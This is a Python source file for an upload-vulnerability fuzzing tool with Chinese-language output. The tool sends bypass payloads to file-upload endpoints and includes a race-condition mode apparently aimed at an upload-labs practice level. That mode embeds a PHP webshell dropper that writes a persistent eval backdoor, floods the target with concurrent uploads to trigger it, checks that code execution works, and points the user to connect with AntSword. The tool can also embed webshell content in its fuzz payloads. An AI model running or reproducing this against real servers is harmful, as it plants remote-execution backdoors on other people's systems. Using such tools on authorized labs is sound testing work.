#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Upload Auto Fuzz - 文件上传漏洞自动化 Fuzz 测试工具

使用方式:
    python main.py                          (使用默认的 input/request.txt 和 input/payload.txt)
    python main.py -r myreq.txt -p mypay.txt
    python main.py --dry-run
    python main.py -l php asp --proxy http://127.0.0.1:8080

Author: Diger_Young
Version: 2.0.0
License: MIT
"""

import sys
import os
import argparse
import time
import threading
import queue

try:
    import requests as req_lib
except ImportError:
    print("[错误] 需要安装 'requests' 库，请执行: pip install requests")
    sys.exit(1)

# Add project root to path
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from upload_fuzz import __version__
from upload_fuzz.core.logger import Logger
from upload_fuzz.core.config import FuzzConfig
from upload_fuzz.core.factory import PayloadFactory
from upload_fuzz.http.parser import parse_raw_request, find_upload_part_in_request
from upload_fuzz.http.sender import send_request
from upload_fuzz.analysis.analyzer import ResponseAnalyzer
from upload_fuzz.utils.helpers import extract_filename_parts
from upload_fuzz.utils.constants import VERSION, MAX_PAYLOADS_DEFAULT


# Default input directory
INPUT_DIR = 'input'
OUTPUT_DIR = 'output'


def print_banner():
    banner = """
\033[36m
  _   _   _   _   _   _   _     _   _   _   _
 / \\ / \\ / \\ / \\ / \\ / \\ / \\   / \\ / \\ / \\ / \\
( U | p | l | o | a | d | _ ) ( A | u | t | o )
 \\_/ \\_/ \\_/ \\_/ \\_/ \\_/ \\_/   \\_/ \\_/ \\_/ \\_/
  _   _   _   _     _   _   _   _   _   _
 / \\ / \\ / \\ / \\   / \\ / \\ / \\ / \\ / \\ / \\
( F | u | z | z ) ( v | {} | . | {} )
 \\_/ \\_/ \\_/ \\_/   \\_/ \\_/ \\_/ \\_/ \\_/ \\_/
\033[0m
\033[33m  File Upload Vulnerability Testing Tool v{}
  Author: Diger_Young 
\033[0m""".format(VERSION.split('.')[0], VERSION.split('.')[1], VERSION)
    print(banner)


def parse_args():
    parser = argparse.ArgumentParser(
        description='Upload Auto Fuzz - 文件上传漏洞自动化测试工具',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
使用示例:
  %(prog)s                          (使用默认的 input/request.txt 和 input/payload.txt)
  %(prog)s -r myreq.txt -p mypay.txt
  %(prog)s -l php asp
  %(prog)s --proxy http://127.0.0.1:8080
  %(prog)s --delay 0.5 --max-payloads 100
  %(prog)s --dry-run
        """
    )

    parser.add_argument('-r', '--request', default=None,
                        help='原始 HTTP 请求文件路径 (默认: input/request.txt)')
    parser.add_argument('-p', '--payload', default=None,
                        help='上传部分模板文件路径 (默认: input/payload.txt)')
    parser.add_argument('-l', '--languages', nargs='+', default=['php', 'asp', 'aspx', 'jsp'],
                        choices=['php', 'asp', 'aspx', 'jsp'],
                        help='目标后端语言 (默认: 全部)')
    parser.add_argument('-o', '--output', default=None,
                        help='结果输出文件 (默认: 仅终端输出)')
    parser.add_argument('--proxy', default=None,
                        help='代理地址 (例如: http://127.0.0.1:8080)')
    parser.add_argument('--timeout', type=int, default=10,
                        help='请求超时时间，单位秒 (默认: 10)')
    parser.add_argument('--delay', type=float, default=0,
                        help='请求间隔时间，单位秒 (默认: 0)')
    parser.add_argument('--max-payloads', type=int, default=MAX_PAYLOADS_DEFAULT,
                        help='最大生成 payload 数量 (默认: {})'.format(MAX_PAYLOADS_DEFAULT))
    parser.add_argument('--dry-run', action='store_true',
                        help='仅生成 payload，不发送请求')
    parser.add_argument('--no-webshell', action='store_true',
                        help='不在 payload 中包含 WebShell 内容')
    parser.add_argument('--enable-strategies', nargs='+', default=None,
                        help='仅启用指定的绕过策略 (按名称)')
    parser.add_argument('--disable-strategies', nargs='+', default=None,
                        help='禁用指定的绕过策略 (按名称)')
    parser.add_argument('-v', '--verbose', action='store_true',
                        help='详细输出模式')
    parser.add_argument('--follow-redirects', action='store_true',
                        help='跟随 HTTP 重定向')
    parser.add_argument('--race-mode', action='store_true',
                        help='条件竞争模式（Pass-18）：高频上传并同时访问，利用文件删除前的时间窗口执行代码')
    parser.add_argument('--race-threads', type=int, default=20,
                        help='条件竞争模式的并发线程数 (默认: 20)')
    parser.add_argument('--race-rounds', type=int, default=50,
                        help='条件竞争模式的上传轮数 (默认: 50)')

    return parser.parse_args()


def resolve_input_path(filename, arg_value):
    """Resolve input file path: use arg if provided, else check input/ dir, else current dir."""
    if arg_value:
        return arg_value
    # Check input/ directory first
    input_path = os.path.join(INPUT_DIR, filename)
    if os.path.exists(input_path):
        return input_path
    # Fallback to current directory
    return filename


# Race condition webshell content
RACE_WEBSHELL = "<?php fputs(fopen('shell.php','w'),'<?php @eval($_POST[\"pass\"]) ?>'); ?>"


def _run_race_mode(args, headers_clean, body, host, scheme, path, method, payload_template, proxies):
    """
    条件竞争模式（Pass-18）
    
    原理：服务器先 move_uploaded_file 保存文件，再检查合法性并 unlink 删除。
    利用多线程高频上传并同时访问上传文件，在文件被删除前触发 PHP 执行，
    生成持久的 shell.php 文件。
    """
    url = '{}://{}{}'.format(scheme, host, path)
    base_url = '{}://{}'.format(scheme, host)
    race_success = False
    race_success_count = 0
    total_requests = 0

    # Extract boundary and upload part position from body
    content_type_header = headers_clean.get('Content-Type', headers_clean.get('content-type', ''))
    boundary = None
    if 'boundary=' in content_type_header:
        boundary = content_type_header.split('boundary=')[-1].strip()

    if not boundary:
        Logger.error("无法从请求中提取 multipart boundary，无法使用条件竞争模式")
        sys.exit(1)

    from upload_fuzz.http.parser import find_upload_part_in_request
    upload_start, upload_end, upload_content = find_upload_part_in_request(body, boundary)
    if upload_start is None:
        Logger.error("无法在请求中定位上传部分，无法使用条件竞争模式")
        sys.exit(1)

    # Build the upload filename pattern - use a fixed name for predictability
    import re
    filename_match = re.search(r'filename="([^"]+)"', payload_template)
    if filename_match:
        original_filename = filename_match.group(1)
        # Extract base name without extension
        base_name = original_filename.rsplit('.', 1)[0] if '.' in original_filename else original_filename
    else:
        base_name = 'race'

    # Build race payload body
    race_payload = payload_template
    # Replace filename with predictable name
    race_payload = re.sub(r'filename="[^"]*"', 'filename="race.php"', race_payload)
    # Replace content with race webshell
    content_pattern = r'(Content-Type:[^\r\n]*\r\n\r\n)(.*?)(?:\r\n--|\Z)'
    content_match = re.search(content_pattern, race_payload, re.DOTALL)
    if content_match:
        content_header = content_match.group(1)
        race_payload = race_payload[:content_match.start(2)] + RACE_WEBSHELL + race_payload[content_match.end(2):]
    else:
        # Fallback: just append webshell
        race_payload = payload_template.replace('filename="', 'filename="race.php"')

    # Ensure payload line endings
    race_payload = race_payload.replace('\r\n', '\n').replace('\n', '\r\n')
    if not race_payload.startswith('\r\n'):
        race_payload = '\r\n' + race_payload
    if not race_payload.endswith('\r\n'):
        race_payload = race_payload + '\r\n'

    full_body = body[:upload_start] + '--' + boundary + race_payload + body[upload_end:]

    # Build headers for upload request (remove Content-Length, let requests compute it)
    upload_headers = {}
    for k, v in headers_clean.items():
        if k.lower() != 'content-length':
            upload_headers[k] = v

    # Determine the upload directory from the page
    # Try common paths
    upload_paths_to_try = ['../upload/race.php', 'upload/race.php', '/upload/race.php']

    # Shared state
    success_lock = threading.Lock()

    # Queue for access targets (uploaded file path)
    access_queue = queue.Queue()

    # Counter for total requests
    counter_lock = threading.Lock()

    def uploader_worker():
        """线程：高频上传文件"""
        nonlocal race_success, total_requests
        while not race_success:
            try:
                kwargs = {
                    'method': method,
                    'url': url,
                    'headers': upload_headers,
                    'data': full_body.encode('utf-8', errors='replace'),
                    'timeout': args.timeout,
                    'verify': False,
                    'allow_redirects': args.follow_redirects,
                }
                if proxies:
                    kwargs['proxies'] = proxies

                resp = req_lib.request(**kwargs)
                with counter_lock:
                    total_requests += 1

                # After uploading, immediately try to access the file
                # The file might be at various paths
                for upload_path in upload_paths_to_try:
                    access_queue.put(upload_path)

            except Exception:
                pass

    def access_worker():
        """线程：高频访问上传的文件，触发 PHP 执行"""
        nonlocal race_success, race_success_count, total_requests
        while not race_success:
            try:
                upload_path = access_queue.get(timeout=1)
            except queue.Empty:
                continue

            try:
                # Try to access the uploaded file - this triggers PHP execution
                file_url = '{}/Pass-18/{}'.format(base_url, upload_path.lstrip('/').replace('../upload/', ''))
                
                # Try multiple possible URLs
                urls_to_try = [
                    '{}/upload/race.php'.format(base_url),
                    '{}/Pass-18/upload/race.php'.format(base_url),
                    '{}/upload/race.php'.format(base_url),
                    file_url,
                ]
                
                for target_url in urls_to_try:
                    if race_success:
                        break
                    try:
                        resp = req_lib.get(target_url, timeout=2, verify=False, allow_redirects=False)
                        with counter_lock:
                            total_requests += 1

                        # Check if shell.php was created
                        # If the race webshell executed, it creates shell.php
                        # We can verify by accessing shell.php
                        shell_url = target_url.replace('race.php', 'shell.php')
                        try:
                            shell_resp = req_lib.get(shell_url, timeout=2, verify=False, allow_redirects=False)
                            with counter_lock:
                                total_requests += 1

                            if shell_resp.status_code == 200 and len(shell_resp.content) > 0:
                                # Verify it's actually a PHP file, not just any 200
                                # Send a POST to test
                                test_resp = req_lib.post(shell_url, data={'pass': 'echo "RACE_OK";'},
                                                       timeout=2, verify=False, allow_redirects=False)
                                with counter_lock:
                                    total_requests += 1

                                if 'RACE_OK' in test_resp.text:
                                    with success_lock:
                                        if not race_success:
                                            race_success = True
                                            race_success_count += 1
                                            Logger.info("\n[条件竞争成功!] shell.php 已创建: {}".format(shell_url))
                        except Exception:
                            pass
                    except Exception:
                        pass
            except Exception:
                pass

    # Determine upload path from the upload directory
    # Extract from request path: /Pass-18/index.php -> /Pass-18/
    upload_dir = path.rsplit('/', 1)[0] if '/' in path else ''

    Logger.info("条件竞争模式（Pass-18）")
    Logger.info("并发上传线程: {}".format(args.race_threads))
    Logger.info("总轮数: {}".format(args.race_rounds))
    Logger.info("WebShell: {}".format(RACE_WEBSHELL))
    Logger.info("上传文件名: race.php")
    Logger.info("目标目录: {}".format(upload_dir))
    Logger.info("开始条件竞争攻击...\n")

    # Start uploader threads
    upload_threads = []
    for i in range(args.race_threads):
        t = threading.Thread(target=uploader_worker, daemon=True)
        t.start()
        upload_threads.append(t)

    # Start access threads
    access_threads = []
    for i in range(args.race_threads):
        t = threading.Thread(target=access_worker, daemon=True)
        t.start()
        access_threads.append(t)

    # Wait for race to complete or timeout
    start_time = time.time()
    max_time = args.race_rounds * 0.5  # Rough estimate
    last_count = 0

    try:
        while time.time() - start_time < max_time:
            time.sleep(1)
            elapsed = int(time.time() - start_time)
            with counter_lock:
                current_total = total_requests
            rate = current_total / max(elapsed, 1)
            print('\r  已运行: {}s | 总请求: {} | 速率: {:.0f} req/s'.format(
                elapsed, current_total, rate), end='')
            sys.stdout.flush()

            if race_success:
                print('')
                Logger.info("条件竞争成功! shell.php 已被创建")
                break
    except KeyboardInterrupt:
        Logger.warn("\n用户中断")

    # Print summary
    print('')
    Logger.info("条件竞争测试结束")
    Logger.info("总请求数: {}".format(total_requests))
    Logger.info("运行时间: {:.1f}s".format(time.time() - start_time))
    Logger.info("成功: {}".format(race_success))

    if race_success:
        Logger.info("shell.php 已被持久化，可通过蚁剑连接: {}/upload/shell.php (密码: pass)".format(base_url))
    else:
        Logger.warn("未能触发条件竞争，可尝试增加 --race-threads 或 --race-rounds 参数")


def main():
    args = parse_args()

    print_banner()

    Logger.verbose = args.verbose

    # Resolve input file paths
    request_path = resolve_input_path('request.txt', args.request)
    payload_path = resolve_input_path('payload.txt', args.payload)

    # Read request and payload files
    try:
        with open(request_path, 'r', encoding='utf-8', errors='replace') as f:
            raw_request = f.read()
        Logger.info("请求文件: {}".format(request_path))
    except IOError as e:
        Logger.error("无法读取请求文件 '{}': {}".format(request_path, str(e)))
        Logger.error("请在 input/ 目录创建文件，或使用 -r <路径> 指定文件")
        sys.exit(1)

    try:
        with open(payload_path, 'r', encoding='utf-8', errors='replace') as f:
            payload_template = f.read()
        Logger.info("Payload 文件: {}".format(payload_path))
    except IOError as e:
        Logger.error("无法读取 payload 文件 '{}': {}".format(payload_path, str(e)))
        Logger.error("请在 input/ 目录创建文件，或使用 -p <路径> 指定文件")
        sys.exit(1)

    # Validate payload template
    if 'filename=' not in payload_template:
        Logger.error("Payload 模板必须包含 'filename=' 参数")
        sys.exit(1)

    # Configure
    FuzzConfig.reset()
    config = FuzzConfig()
    config.target_languages = args.languages
    config.max_payloads = args.max_payloads
    config.include_webshell = not args.no_webshell

    # Create output directory
    os.makedirs(OUTPUT_DIR, exist_ok=True)

    # Enable/disable specific strategies
    if args.enable_strategies:
        for name in config.enabled_strategies:
            config.enable_strategy(name, name in args.enable_strategies)

    if args.disable_strategies:
        for name in args.disable_strategies:
            config.enable_strategy(name, False)

    # Setup proxy
    proxies = None
    if args.proxy:
        proxies = {
            'http': args.proxy,
            'https': args.proxy,
        }
        Logger.info("使用代理: {}".format(args.proxy))

    # Print configuration
    enabled_strategies = [k for k, v in config.enabled_strategies.items() if v]
    Logger.info("目标语言: {}".format(', '.join(config.target_languages)))
    Logger.info("已启用策略 ({}): {}".format(len(enabled_strategies), ', '.join(enabled_strategies)))
    Logger.info("最大 payload 数: {}".format(config.max_payloads))
    Logger.info("WebShell 内容: {}".format('已启用' if config.include_webshell else '已禁用'))

    # Create output directory
    os.makedirs(OUTPUT_DIR, exist_ok=True)

    # Parse the raw request (needed for both normal and race mode)
    method, path, headers, body, host, scheme = parse_raw_request(raw_request)
    url = '{}://{}{}'.format(scheme, host, path)

    # Remove Host header for requests library
    headers_clean = {}
    for k, v in headers.items():
        if k.lower() not in ('host', 'content-length'):
            headers_clean[k] = v

    # Race mode handling (Pass-18)
    if args.race_mode:
        _run_race_mode(args, headers_clean, body, host, scheme, path, method,
                       payload_template, proxies)
        return

    Logger.info("目标: {} {}".format(method, url))
    Logger.info("开始 Fuzz 测试...\n")

    # Generate payloads
    Logger.info("正在根据模板生成 payload...")
    factory = PayloadFactory(config)
    payloads = factory.generate_payloads(payload_template)
    Logger.info("共生成 {} 个 payload".format(len(payloads)))

    if args.dry_run:
        Logger.info("试运行模式 - 仅打印 payload 摘要，不发送请求")
        print()

        # Build strategy summary
        strategy_counts = {}
        strategy_descs = {}
        for name, strategy in factory._strategies.items():
            strategy_descs[name] = strategy.description

        for payload_text, strategy_name in payloads:
            if strategy_name not in strategy_counts:
                strategy_counts[strategy_name] = 0
            strategy_counts[strategy_name] += 1

        # Print summary table
        print("\033[36m{:<25s} {:>6s}  {}\033[0m".format("策略名称", "数量", "修改规则"))
        print("-" * 80)
        for name, count in sorted(strategy_counts.items(), key=lambda x: -x[1]):
            desc = strategy_descs.get(name, '')
            print("  \033[33m{:<23s}\033[0m {:>6d}  {}".format(name, count, desc))
        print("-" * 80)
        print("  \033[32m总计: {} 个 payload\033[0m".format(len(payloads)))

        # Save all payloads to file
        dry_run_file = os.path.join(OUTPUT_DIR, 'payloads_dry_run.txt')
        with open(dry_run_file, 'w', encoding='utf-8') as f:
            f.write("Upload Auto Fuzz - 试运行 Payload 列表\n")
            f.write("=" * 60 + "\n\n")
            for i, (payload_text, strategy_name) in enumerate(payloads):
                f.write("--- Payload #{} | 策略: {} ---\n".format(i + 1, strategy_name))
                f.write(payload_text + "\n\n")
        Logger.info("全部 payload 已保存至: {}".format(dry_run_file))
        return

    # Results storage
    results = []
    interesting_payloads = []  # (result, payload_text, strategy_name)
    error_count = 0

    # Initialize response analyzer with baseline
    analyzer = ResponseAnalyzer()
    Logger.info("正在获取基线响应...")

    # Send baseline request with a normal file to establish page baseline
    content_type_header = headers_clean.get('Content-Type', headers_clean.get('content-type', ''))
    baseline_boundary = None
    if 'boundary=' in content_type_header:
        baseline_boundary = content_type_header.split('boundary=')[-1].strip()

    baseline_response = send_request(
        url=url,
        method=method,
        headers=headers_clean,
        body=body,
        timeout=args.timeout,
        proxies=proxies,
        allow_redirects=args.follow_redirects,
    )

    if baseline_response:
        analyzer.set_baseline(baseline_response.text)
        Logger.info("基线响应已设置 (长度: {})".format(len(baseline_response.content)))
    else:
        Logger.warn("无法获取基线响应，将不使用基线对比")

    # Save first few responses for debugging
    debug_response_file = os.path.join(OUTPUT_DIR, 'debug_responses.txt')
    debug_response_count = 5
    debug_saved = 0

    # Clear debug file
    with open(debug_response_file, 'w', encoding='utf-8') as f:
        f.write("Upload Auto Fuzz - 调试响应包\n")
        f.write("目标: {} {}\n\n".format(method, url))

    # Progress bar helper
    total = len(payloads)

    def print_progress(current, total, bar_width=40):
        pct = current / total
        filled = int(bar_width * pct)
        bar = '\033[36m' + '#' * filled + '\033[0m' + '-' * (bar_width - filled)
        extra = ''
        if error_count > 0:
            extra = '  \033[31merr:{}\033[0m'.format(error_count)
        sys.stdout.write('\r  [{}] {}/{} ({:.0%}){}'.format(bar, current, total, pct, extra))
        sys.stdout.flush()

    # Send payloads
    for i, (payload, strategy_name) in enumerate(payloads):
        # Normalize payload line endings to \r\n for HTTP compliance
        payload_crlf = payload.replace('\r\n', '\n').replace('\n', '\r\n')

        # Build the full request body by replacing the upload part
        content_type_header = headers_clean.get('Content-Type', headers_clean.get('content-type', ''))
        boundary = None
        if 'boundary=' in content_type_header:
            boundary = content_type_header.split('boundary=')[-1].strip()

        if boundary:
            upload_start, upload_end, upload_content = find_upload_part_in_request(body, boundary)
            if upload_content is not None:
                # Ensure payload starts with \r\n (boundary separator)
                if not payload_crlf.startswith('\r\n'):
                    payload_crlf = '\r\n' + payload_crlf
                # Ensure payload ends with \r\n (separator before next boundary)
                if not payload_crlf.endswith('\r\n'):
                    payload_crlf = payload_crlf + '\r\n'
                new_body = body[:upload_start] + '--' + boundary + payload_crlf + body[upload_end:]
            else:
                new_body = body
        else:
            new_body = body

        # Send request
        response = send_request(
            url=url,
            method=method,
            headers=headers_clean,
            body=new_body,
            timeout=args.timeout,
            proxies=proxies,
            allow_redirects=args.follow_redirects,
        )

        # Analyze response
        result = analyzer.analyze_response(response, i + 1)
        results.append(result)

        # Track errors
        if result['status'] == 'ERROR':
            error_count += 1

        # Save first few responses for debugging
        if response is not None and debug_saved < debug_response_count:
            with open(debug_response_file, 'a', encoding='utf-8') as f:
                _, ext, _ = extract_filename_parts(payload)
                f.write("=" * 60 + "\n")
                f.write("Payload #{} | 策略: {} | ext: {} | status: {} | code: {} | length: {} | indication: {}\n".format(
                    i + 1, strategy_name, ext or '?', result['status'], result['status_code'],
                    result['length'], result['indication']
                ))
                f.write("-- Request Payload --\n")
                f.write(payload[:800] + "\n")
                f.write("-- Response Headers --\n")
                for k, v in response.headers.items():
                    f.write("{}: {}\n".format(k, v))
                f.write("-- Response Body --\n")
                f.write(response.text + "\n\n")
            debug_saved += 1

        # Check for interesting results
        indication = result['indication']
        if indication in ('LIKELY_SUCCESS', 'REDIRECT'):
            interesting_payloads.append((result, payload, strategy_name))

        # Update progress bar
        print_progress(i + 1, total)

        # Delay between requests
        if args.delay > 0:
            time.sleep(args.delay)

    # Clear progress line and print summary
    print('\n')
    print("=" * 70)
    Logger.info("Fuzz 测试完成!")
    Logger.info("共发送 {} 个 payload (请求失败: {})".format(len(results), error_count))
    if debug_saved > 0:
        Logger.info("调试响应包已保存至: {} (前 {} 个)".format(debug_response_file, debug_saved))

    # Build strategy summary for fuzz results
    strategy_stats = {}
    strategy_descs = {}
    for name, strategy in factory._strategies.items():
        strategy_descs[name] = strategy.description

    for payload_text, strategy_name in payloads:
        if strategy_name not in strategy_stats:
            strategy_stats[strategy_name] = {'total': 0, 'success': 0, 'fail': 0, 'other': 0}
        strategy_stats[strategy_name]['total'] += 1

    for idx, (r, payload_text, sname) in enumerate(interesting_payloads):
        if sname in strategy_stats:
            strategy_stats[sname]['success'] += 1

    for r in results:
        ind = r['indication']
        # Find the strategy for this result index
        if r['index'] - 1 < len(payloads):
            _, sname = payloads[r['index'] - 1]
        else:
            sname = 'unknown'
        if sname in strategy_stats:
            if ind == 'LIKELY_FAIL':
                strategy_stats[sname]['fail'] += 1
            elif ind not in ('LIKELY_SUCCESS', 'REDIRECT'):
                strategy_stats[sname]['other'] += 1

    # Print strategy summary table
    print("\n\033[36m{:<22s} {:>5s} {:>5s} {:>5s}  {}\033[0m".format(
        "策略", "总数", "成功", "失败", "修改规则"))
    print("-" * 80)
    for name in sorted(strategy_stats.keys(), key=lambda x: strategy_stats[x]['success'], reverse=True):
        s = strategy_stats[name]
        desc = strategy_descs.get(name, '')
        if s['success'] > 0:
            color = '\033[32m'
        elif s['total'] == s['fail']:
            color = '\033[31m'
        else:
            color = '\033[33m'
        print("  {}{:<20s}\033[0m {:>5d} {:>5d} {:>5d}  {}".format(
            color, name, s['total'], s['success'], s['fail'], desc))
    print("-" * 80)
    total_success = sum(s['success'] for s in strategy_stats.values())
    total_all = sum(s['total'] for s in strategy_stats.values())
    print("  \033[32m总计: {} 个 payload, {} 个疑似绕过\033[0m".format(total_all, total_success))

    # Save interesting payloads to file
    if interesting_payloads:
        success_file = os.path.join(OUTPUT_DIR, 'payloads_success.txt')
        with open(success_file, 'w', encoding='utf-8') as f:
            f.write("Upload Auto Fuzz - 可疑绕过 Payload\n")
            f.write("=" * 60 + "\n")
            f.write("目标: {} {}\n".format(method, url))
            f.write("可疑结果数: {}\n\n".format(len(interesting_payloads)))
            for idx, (r, payload_text, sname) in enumerate(interesting_payloads):
                f.write("--- 策略: {} | 状态码: {} | 长度: {} | 判定: {} ---\n".format(
                    sname, r['status_code'], r['length'], r['indication']
                ))
                f.write(payload_text + "\n\n")
        Logger.info("可疑绕过 Payload 已保存至: {}".format(success_file))

    # Write output file if requested
    if args.output:
        try:
            with open(args.output, 'w', encoding='utf-8') as f:
                f.write("Upload Auto Fuzz 测试结果\n")
                f.write("=" * 60 + "\n\n")
                f.write("目标: {} {}\n".format(method, url))
                f.write("共发送 payload: {}\n\n".format(len(results)))

                for r in results:
                    f.write("Payload #{index}: 状态={status} 状态码={code} 长度={length} 判定={indication}\n".format(
                        index=r['index'],
                        status=r['status'],
                        code=r['status_code'],
                        length=r['length'],
                        indication=r['indication'],
                    ))

                if interesting_payloads:
                    f.write("\n可疑绕过 Payload:\n")
                    for idx, (r, payload_text, sname) in enumerate(interesting_payloads):
                        f.write("\n--- #{} | 策略: {} | 状态码: {} | 长度: {} | 判定: {} ---\n".format(
                            idx + 1, sname, r['status_code'], r['length'], r['indication']
                        ))
                        f.write(payload_text + "\n")

            Logger.info("结果已写入: {}".format(args.output))
        except IOError as e:
            Logger.error("无法写入输出文件: {}".format(str(e)))


if __name__ == '__main__':
    main()
